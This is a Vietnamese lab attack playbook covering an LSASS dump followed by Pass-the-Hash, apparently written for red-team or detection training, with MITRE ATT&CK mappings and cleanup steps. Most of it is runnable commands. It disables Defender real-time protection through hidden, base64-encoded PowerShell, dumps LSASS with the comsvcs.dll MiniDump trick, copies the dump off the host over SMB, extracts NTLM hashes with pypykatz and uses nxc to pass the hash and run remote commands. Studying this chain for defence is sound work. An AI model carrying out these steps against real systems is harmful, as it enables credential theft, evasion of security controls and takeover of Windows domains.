# Kịch bản tấn công — LSASS Dump → Pass-the-Hash

> ⚠️ Chỉ chạy trong lab cô lập, tự dựng. Các bước dưới đây vô hiệu hóa Windows Defender
> thật sự (không phải mô phỏng) — không chạy ngoài môi trường test.

**Tiền đề:** `it.admin` (Domain Admin) đã từng đăng nhập vào WS01 trước đó (ví dụ để cài
phần mềm/cấu hình máy) — nên credential của it.admin đang nằm trong bộ nhớ LSASS của
WS01. Đây là tình huống thực tế rất phổ biến: admin RDP/đăng nhập vào máy trạm thường để
troubleshoot, không biết mình đang để lộ credential đặc quyền cho bất kỳ ai chiếm được máy
đó sau này.

## Bước 0 — Chuẩn bị

Trên WS01 (với quyền admin cục bộ, giả định kẻ tấn công đã có chỗ đứng ban đầu — ví dụ từ
kịch bản T1110 trước đó):

```powershell
# Kiểm tra LSASS đang chạy, lấy PID
Get-Process lsass | Select-Object Id

# Thư mục tạm cho file dump
New-Item -ItemType Directory -Path C:\temp -Force
```

## Bước 1 — Defense Evasion lần 1: loại trừ đường dẫn (T1562.001)

```powershell
Add-MpPreference -ExclusionPath "C:\temp"
```

**Lưu ý quan trọng:** path exclusion **không** ngăn được Defender's behavioral detection —
Defender bắt theo *hành vi* đọc bộ nhớ LSASS, không theo việc file dump nằm ở đâu. Bước
này sẽ không đủ để dump thành công (xem Bước 3).

## Bước 2 — Thực thi qua PowerShell mã hóa (T1059.001)

```powershell
$cmd = 'Add-MpPreference -ExclusionPath "C:\temp"'
$bytes = [System.Text.Encoding]::Unicode.GetBytes($cmd)
$encoded = [Convert]::ToBase64String($bytes)
powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand $encoded
```

`-EncodedCommand` + `-WindowStyle Hidden` là kỹ thuật che giấu phổ biến — không hiện cửa
sổ, nội dung lệnh thật bị mã hóa base64 trên command line (Sysmon EID 1 chỉ thấy chuỗi mã
hóa, không thấy lệnh gốc). Script Block Logging (4104) mới giải mã được nội dung thật.

## Bước 3 — Dump LSASS lần 1: bị Defender chặn

```cmd
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <PID_lsass> C:\temp\lsass.dmp full
```

Kỹ thuật LOLBin: `comsvcs.dll` là DLL hợp pháp của Windows (COM+ services), có hàm xuất
`MiniDump` vốn dùng để debug — bị lạm dụng để dump bộ nhớ tiến trình bất kỳ, bao gồm LSASS.
Vì `rundll32.exe` là binary ký số của Microsoft, kỹ thuật này né được nhiều AV dựa trên
reputation/signature.

**Kết quả mong đợi ở bước này: THẤT BẠI.** Defender's Real-Time Protection phát hiện hành
vi đọc bộ nhớ LSASS bất thường và chặn, dù đã có path exclusion ở Bước 1. Đây là bằng
chứng sống cho nguyên tắc "path exclusion ≠ behavioral exclusion".

## Bước 4 — Defense Evasion lần 2: tắt Real-Time Protection

```powershell
$cmd2 = 'Set-MpPreference -DisableRealtimeMonitoring $true'
$bytes2 = [System.Text.Encoding]::Unicode.GetBytes($cmd2)
$encoded2 = [Convert]::ToBase64String($bytes2)
powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand $encoded2
```

**Nếu Tamper Protection đang bật, lệnh này sẽ thất bại âm thầm** (không báo lỗi rõ ràng,
nhưng RTP vẫn bật). Tamper Protection chặn các thay đổi cấu hình Defender qua script —
phải tắt thủ công qua Windows Security GUI trước (Virus & threat protection settings →
Tamper Protection → Off) nếu muốn tái hiện bước này.

## Bước 5 — Dump LSASS lần 2: thành công

```cmd
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <PID_lsass> C:\temp\lsass.dmp full
```

Lần này không bị chặn. File `lsass.dmp` (~50-60 MB) xuất hiện trong `C:\temp`.

## Bước 6 — Kéo file dump về Kali, trích xuất hash

Trên Kali:

```bash
smbclient //<IP_WS01>/C$ -U '<DOMAIN>\<admin_account>' -c 'get temp\lsass.dmp /tmp/lsass.dmp'
```

**⚠️ Không gõ mật khẩu trực tiếp trên command line** (dù trong lệnh `-U 'user%password'`
hay bất kỳ dạng nào) — nó bị ghi vào shell history và có thể lộ qua process listing. Nhập
tương tác khi được hỏi, hoặc dùng credential file với quyền hạn chế.

```bash
pypykatz lsa minidump /tmp/lsass.dmp
```

Kết quả trả về NTLM hash của các tài khoản có session trong LSASS — bao gồm `it.admin`.
**WDigest bị tắt mặc định trên Windows hiện đại**, nên sẽ không thấy mật khẩu plaintext —
chỉ có NTLM hash, đủ để Pass-the-Hash.

## Bước 7 — Pass-the-Hash sang máy khác (T1021.002)

```bash
nxc smb <IP_WS02> -u it.admin -H <NTLM_hash> -d <DOMAIN>
```

`-H` truyền thẳng NTLM hash thay vì mật khẩu — **Pass-the-Hash bỏ qua hoàn toàn bước nhập
mật khẩu**, giao thức NTLM chấp nhận hash đã băm sẵn để tính response, không cần biết mật
khẩu gốc. Vì vậy đổi mật khẩu là cách duy nhất vô hiệu hóa một hash đã bị đánh cắp.

`Pwn3d!` trong output nghĩa là tài khoản có quyền local admin trên máy đích — ở đây vì
`it.admin` là Domain Admin nên có quyền trên mọi máy trong domain.

## Bước 8 — Thực thi lệnh từ xa

```bash
nxc smb <IP_WS02> -u it.admin -H <NTLM_hash> -d <DOMAIN> -x "whoami & hostname"
```

**Cạm bẫy đã gặp thật:** nxc mặc định thử WMIEXEC (qua DCOM/RPC) trước — nếu port RPC
động bị tường lửa chặn, nó tự động rơi về ATEXEC (tạo scheduled task tạm thời để chạy
lệnh, qua Task Scheduler service). Hai phương pháp này để lại dấu vết khác nhau trên log
(ATEXEC sinh Event 4698 — tạo scheduled task), nên khi điều tra không được giả định chỉ có
một kiểu artifact.

## Dọn dẹp sau khi test

```powershell
# Trên WS01
Set-MpPreference -DisableRealtimeMonitoring $false
Remove-MpPreference -ExclusionPath "C:\temp"
Remove-Item C:\temp\lsass.dmp -Force
# Bật lại Tamper Protection qua GUI nếu đã tắt
```

```bash
# Trên Kali
rm /tmp/lsass.dmp
```

**Đổi mật khẩu của mọi tài khoản đã bị dump** (ở đây là `it.admin` và bất kỳ tài khoản nào
khác có session trong LSASS lúc dump) — hash đã bị trích xuất vẫn dùng được cho Pass-the-
Hash cho tới khi mật khẩu đổi.

## Ánh xạ MITRE ATT&CK

| Bước | Kỹ thuật | ID |
|---|---|---|
| Thực thi qua PowerShell mã hóa | PowerShell | T1059.001 |
| Loại trừ path, tắt Real-Time Protection | Impair Defenses | T1562.001 |
| Dump LSASS qua comsvcs.dll | OS Credential Dumping: LSASS Memory | T1003.001 |
| Pass-the-Hash sang WS02 | Remote Services: SMB/Admin Shares | T1021.002 |
| Thực thi lệnh qua ATEXEC | Scheduled Task | T1053.005 |
